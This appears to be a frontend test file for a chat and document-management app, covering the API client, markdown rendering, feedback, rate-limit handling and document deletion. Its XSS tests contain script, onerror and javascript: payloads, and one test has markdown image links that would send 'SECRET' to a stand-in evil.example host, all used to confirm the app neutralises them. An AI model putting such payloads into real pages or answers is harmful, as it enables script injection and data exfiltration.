import { act, fireEvent, render, screen, waitFor } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";
import {
  api,
  ApiError,
  apiFetch,
  clearStoredToken,
  getStoredToken,
  setStoredToken,
  setUnauthorizedHandler,
} from "../api/client";
import { ChatComposer } from "../features/chat/ChatComposer";
import { FeedbackActions } from "../features/chat/FeedbackActions";
import { MarkdownAnswer } from "../features/chat/MarkdownAnswer";
import { DeleteDocumentDialog } from "../features/knowledge/DeleteDocumentDialog";
import { DocumentsTable } from "../features/knowledge/DocumentsTable";

afterEach(() => {
  vi.restoreAllMocks();
  vi.useRealTimers();
  clearStoredToken();
  setUnauthorizedHandler(null);
});

describe("apiFetch", () => {
  it("attaches bearer token, parses error envelope, handles 401/429 and network failure", async () => {
    setStoredToken("tok-123");
    const fetchMock = vi.spyOn(globalThis, "fetch");

    fetchMock.mockResolvedValueOnce(
      new Response(JSON.stringify({ ok: true }), { status: 200 }),
    );
    await apiFetch("/v1/me");
    const callHeaders = fetchMock.mock.calls[0]?.[1]?.headers as Headers;
    expect(callHeaders.get("Authorization")).toBe("Bearer tok-123");

    fetchMock.mockResolvedValueOnce(
      new Response(
        JSON.stringify({
          error: { code: "rate_limited", message: "Slow down", request_id: "req-429" },
        }),
        { status: 429, headers: { "Retry-After": "12" } },
      ),
    );
    await expect(apiFetch("/v1/hubs")).rejects.toMatchObject({
      status: 429,
      code: "rate_limited",
      requestId: "req-429",
      retryAfterSeconds: 12,
    });

    const onUnauth = vi.fn();
    setUnauthorizedHandler(onUnauth);
    fetchMock.mockResolvedValueOnce(
      new Response(
        JSON.stringify({
          error: { code: "unauthorized", message: "Expired", request_id: "req-401" },
        }),
        { status: 401 },
      ),
    );
    await expect(apiFetch("/v1/me")).rejects.toBeInstanceOf(ApiError);
    expect(getStoredToken()).toBeNull();
    expect(onUnauth).toHaveBeenCalledTimes(1);

    fetchMock.mockRejectedValueOnce(new TypeError("Failed to fetch"));
    await expect(apiFetch("/v1/me")).rejects.toMatchObject({
      status: 0,
      code: "network_error",
    });
  });
});

describe("XSS safety and no invented scores", () => {
  it("renders dangerous markup and javascript links as inert text, and allows safe https links", () => {
    const { container } = render(
      <MarkdownAnswer
        text={
          'Hello <script>alert(1)</script> <img src=x onerror=alert(1)> [bad](javascript:alert(1)) [safe](https://example.com)'
        }
      />,
    );
    expect(container.querySelector("script")).toBeNull();
    expect(container.querySelector("img")).toBeNull();
    const badLink = container.querySelector('a[href^="javascript:"]');
    expect(badLink).toBeNull();
    const safeLink = screen.getByRole("link", { name: "safe" });
    expect(safeLink).toHaveAttribute("href", "https://example.com");
    expect(safeLink).toHaveAttribute("target", "_blank");
    expect(safeLink).toHaveAttribute("rel", "noopener noreferrer");
  });

  it("never renders a markdown image, so an answer cannot make the browser fetch a URL (F8)", () => {
    const { container } = render(
      <MarkdownAnswer
        text={
          "Twenty days. ![status](https://evil.example/log?d=SECRET) ![ref][r]\n\n[r]: https://evil.example/r?d=SECRET"
        }
      />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.innerHTML).not.toContain("evil.example");
    expect(container.textContent).toContain("Twenty days.");
  });

  it("renders document title with markup as text and renders no invented score elements", () => {
    const { container } = render(
      <DocumentsTable
        items={[
          {
            id: "doc-1",
            title: "<img src=x onerror=alert(1)> Policy",
            source_name: "policy.pdf",
            scope: "hub",
            version: 1,
            status: "active",
            restricted: false,
            chunk_count: 3,
            created_at: "2026-11-30T00:00:00Z",
            updated_at: "2026-11-30T00:00:00Z",
          },
        ]}
        canEdit={false}
        onEditAccess={() => undefined}
        onDelete={() => undefined}
        hasPrevious={false}
        hasNext={false}
        onPrevious={() => undefined}
        onNext={() => undefined}
      />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(screen.getByText(/<img src=x onerror=alert\(1\)> Policy/)).toBeInTheDocument();
    expect(container.textContent).not.toMatch(/%|Match|Confidence|Cosine/i);
  });
});

describe("Feedback rollback and 429 countdown", () => {
  it("rolls back optimistic feedback rating on API failure", async () => {
    vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(
      new Response(JSON.stringify({ error: { code: "internal_error", message: "fail" } }), {
        status: 500,
      }),
    );

    render(<FeedbackActions messageId="m-1" answerText="Answer" />);
    const upBtn = screen.getByRole("button", { name: "Thumbs up" });
    fireEvent.click(upBtn);

    await waitFor(() => {
      expect(screen.getByRole("alert")).toHaveTextContent("Could not save feedback.");
    });
    expect(upBtn).toHaveAttribute("aria-pressed", "false");
  });

  it("shows the 429 countdown but still accepts a message, which waits for the cooldown", () => {
    vi.useFakeTimers();
    const onSend = vi.fn();
    const { rerender } = render(
      <ChatComposer
        value="What is policy?"
        onChange={() => undefined}
        onSend={onSend}
        onStop={() => undefined}
        streaming={false}
        cooldownSeconds={2}
      />,
    );
    // The queue holds the message until the cooldown ends, so sending is not blocked.
    expect(screen.getByText(/The next message sends in 2s/)).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Send question" })).toBeEnabled();

    act(() => {
      vi.advanceTimersByTime(2000);
    });
    rerender(
      <ChatComposer
        value="What is policy?"
        onChange={() => undefined}
        onSend={onSend}
        onStop={() => undefined}
        streaming={false}
        cooldownSeconds={0}
      />,
    );
    expect(screen.queryByText(/The next message sends in/)).not.toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Send question" })).toBeEnabled();
  });
});

describe("Document delete", () => {
  const doc = {
    id: "doc-9",
    title: "Old policy",
    source_name: "old.pdf",
    scope: "hub",
    version: 1,
    status: "active",
    restricted: false,
    chunk_count: 2,
    created_at: "2026-11-30T00:00:00Z",
    updated_at: "2026-11-30T00:00:00Z",
  };

  it("apiFetch returns undefined for a 204 reply and deleteDocument calls the hub route", async () => {
    setStoredToken("tok-1");
    const fetchMock = vi
      .spyOn(globalThis, "fetch")
      .mockResolvedValueOnce(new Response(null, { status: 204 }));
    await expect(api.deleteDocument("hub-1", "doc-9")).resolves.toBeUndefined();
    expect(String(fetchMock.mock.calls[0]?.[0])).toContain("/v1/hubs/hub-1/documents/doc-9");
    expect(fetchMock.mock.calls[0]?.[1]?.method).toBe("DELETE");
  });

  it("shows the Delete button only to editors", () => {
    const props = {
      items: [doc],
      onEditAccess: () => undefined,
      onDelete: () => undefined,
      hasPrevious: false,
      hasNext: false,
      onPrevious: () => undefined,
      onNext: () => undefined,
    };
    const { rerender } = render(<DocumentsTable {...props} canEdit={false} />);
    expect(screen.queryByRole("button", { name: "Delete" })).toBeNull();
    rerender(<DocumentsTable {...props} canEdit />);
    expect(screen.getByRole("button", { name: "Delete" })).toBeInTheDocument();
  });

  it("confirm deletes then refreshes; an API error is shown and nothing is refreshed", async () => {
    setStoredToken("tok-1");
    const onDeleted = vi.fn();
    const onClose = vi.fn();
    const fetchMock = vi
      .spyOn(globalThis, "fetch")
      .mockResolvedValueOnce(
        new Response(JSON.stringify({ error: { code: "not_found", message: "Document not found." } }), {
          status: 404,
        }),
      )
      .mockResolvedValueOnce(new Response(null, { status: 204 }));
    render(
      <DeleteDocumentDialog hubId="hub-1" document={doc} onClose={onClose} onDeleted={onDeleted} />,
    );

    fireEvent.click(screen.getByRole("button", { name: "Delete" }));
    expect(await screen.findByRole("alert")).toHaveTextContent("Document not found.");
    expect(onDeleted).not.toHaveBeenCalled();

    fireEvent.click(screen.getByRole("button", { name: "Delete" }));
    await waitFor(() => expect(onDeleted).toHaveBeenCalledTimes(1));
    expect(fetchMock).toHaveBeenCalledTimes(2);
  });
});
